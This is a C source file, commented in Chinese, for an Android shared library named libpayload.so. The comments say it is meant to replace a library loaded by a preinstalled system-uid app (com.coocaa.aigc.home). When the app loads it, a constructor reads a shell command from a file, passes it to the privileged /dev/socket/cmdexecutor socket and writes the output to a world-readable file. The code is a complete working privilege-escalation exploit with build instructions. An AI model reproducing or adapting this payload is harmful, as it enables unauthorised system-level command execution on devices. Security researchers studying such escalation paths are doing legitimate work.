/*
 * payload.c —— 注入到 uid 1000 进程里的 .so
 *
 * 用法：把编译出的 libpayload.so 覆盖到某个预装应用（本机是 com.coocaa.aigc.home，
 * uid 1000 = system）启动时必然加载的库上，然后冷启动该应用。
 * constructor 会在「uid 1000 进程」中执行，于是可以连 /dev/socket/cmdexecutor。
 *
 * 流程：
 *   1. 读 /data/ccos/rcmd（shell 660 写好的 shell 命令）
 *   2. 连 /dev/socket/cmdexecutor（0660 root:system）
 *   3. 发 [2 字节小端长度] + "<pid>|<cmd>"
 *   4. 收输出（首包阻塞，之后 MSG_DONTWAIT，服务端不会主动关连接）
 *   5. 把输出写 /data/ccos/rout（顺手 fchmod 0666，方便 shell 读）
 *
 * 约束：
 *   - 纯 syscall、无 libc，只能静态/独立链接，避免依赖目标进程的 libc 版本；
 *   - 不能 fork 常驻：payload 结束后进程继续跑，fork 出来的子进程会被应用
 *     的 force-stop / 崩溃一起带走（实测不稳定），所以这里只做一次性执行。
 *
 * 编译：
 *   clang --target=armv7a-linux-androideabi -nostdlib -shared -fPIC \
 *         -fuse-ld=lld -O2 -fno-builtin -o libpayload.so payload.c
 */

typedef unsigned int u32;

static inline long sc(long n, long a, long b, long c, long d, long e, long f) {
  register long r0 asm("r0") = a;
  register long r1 asm("r1") = b;
  register long r2 asm("r2") = c;
  register long r3 asm("r3") = d;
  register long r4 asm("r4") = e;
  register long r5 asm("r5") = f;
  register long r7 asm("r7") = n;
  asm volatile("svc 0" : "+r"(r0)
               : "r"(r1), "r"(r2), "r"(r3), "r"(r4), "r"(r5), "r"(r7)
               : "memory");
  return r0;
}
static long sys_write(int fd, const void *p, unsigned n) { return sc(4, fd, (long)p, n, 0, 0, 0); }
static long sys_read(int fd, void *p, unsigned n) { return sc(3, fd, (long)p, n, 0, 0, 0); }
static long sys_open(const char *p, int fl, int mode) { return sc(5, (long)p, fl, mode, 0, 0, 0); }
static long sys_close(int fd) { return sc(6, fd, 0, 0, 0, 0, 0); }
static long sys_socket(int d, int t, int p) { return sc(281, d, t, p, 0, 0, 0); }
static long sys_connect(int fd, void *a, int l) { return sc(283, fd, (long)a, l, 0, 0, 0); }
static long sys_sendto(int fd, void *b, unsigned l, int fl) { return sc(290, fd, (long)b, l, fl, 0, 0); }
static long sys_recvfrom(int fd, void *b, unsigned l, int fl) { return sc(292, fd, (long)b, l, fl, 0, 0); }
static long sys_getpid(void) { return sc(20, 0, 0, 0, 0, 0, 0); }
static long sys_fchmod(int fd, int mode) { return sc(94, fd, mode, 0, 0, 0, 0); }

static unsigned slen(const char *s) { unsigned n = 0; while (s[n]) n++; return n; }

struct sockaddr_un {
  unsigned short sa_family;
  char path[108];
};

/* 连 /dev/socket/cmdexecutor（AF_UNIX 路径命名空间） */
static int ce_connect(void) {
  struct sockaddr_un a;
  char *p = (char *)&a;
  for (unsigned i = 0; i < sizeof(a); i++) p[i] = 0;
  a.sa_family = 1;
  const char *path = "/dev/socket/cmdexecutor";
  unsigned pl = slen(path);
  for (unsigned i = 0; i < pl && i < 106; i++) a.path[i] = path[i];
  int fd = (int)sys_socket(1, 1, 0);
  if (fd < 0) return -1;
  if (sys_connect(fd, &a, 2 + (int)pl + 1) < 0) { sys_close(fd); return -1; }
  return fd;
}

static void wrfile(const char *path, const char *data, int len) {
  int fd = (int)sys_open(path, 0x241, 0666);   /* O_WRONLY|O_CREAT|O_TRUNC */
  if (fd >= 0) {
    sys_fchmod(fd, 0666);
    if (len > 0) sys_write(fd, data, (unsigned)len);
    sys_close(fd);
  }
}

__attribute__((constructor)) static void payload_init(void) {
  char cmd[512];
  int cn = 0;
  int f = (int)sys_open("/data/ccos/rcmd", 0, 0);
  if (f >= 0) {
    cn = (int)sys_read(f, cmd, sizeof(cmd) - 1);
    sys_close(f);
    if (cn < 0) cn = 0;
  }
  if (cn == 0) {
    const char *m = "no_rcmd\n";
    wrfile("/data/ccos/rout", m, (int)slen(m));
    return;
  }
  cmd[cn] = 0;
  while (cn > 0 && (cmd[cn - 1] == '\n' || cmd[cn - 1] == '\r')) cmd[--cn] = 0;

  int c = ce_connect();
  if (c < 0) {
    const char *m = "ce_connect_fail\n";
    wrfile("/data/ccos/rout", m, (int)slen(m));
    return;
  }
  char msg[600];
  int n = 0;
  long pid = sys_getpid();
  char dig[16]; int dn = 0;
  if (pid == 0) dig[dn++] = '0';
  while (pid > 0) { dig[dn++] = (char)('0' + (pid % 10)); pid /= 10; }
  while (dn > 0) msg[n++] = dig[--dn];
  msg[n++] = '|';
  for (int i = 0; i < cn && n < 560; i++) msg[n++] = cmd[i];
  char hdr[600];
  hdr[0] = (char)(n & 0xff);
  hdr[1] = (char)((n >> 8) & 0xff);
  for (int i = 0; i < n; i++) hdr[2 + i] = msg[i];
  sys_sendto(c, hdr, (unsigned)(n + 2), 0);

  char out[8192];
  int total = 0;
  for (;;) {
    char buf[1024];
    /* 首包阻塞；之后带 MSG_DONTWAIT(0x40)，服务端不会关连接 */
    long rd = sys_recvfrom(c, buf, sizeof(buf), total > 0 ? 0x40 : 0);
    if (rd <= 0) break;
    for (long i = 0; i < rd && total < (int)sizeof(out) - 1; i++) out[total++] = buf[i];
  }
  sys_close(c);
  wrfile("/data/ccos/rout", out, total);
}
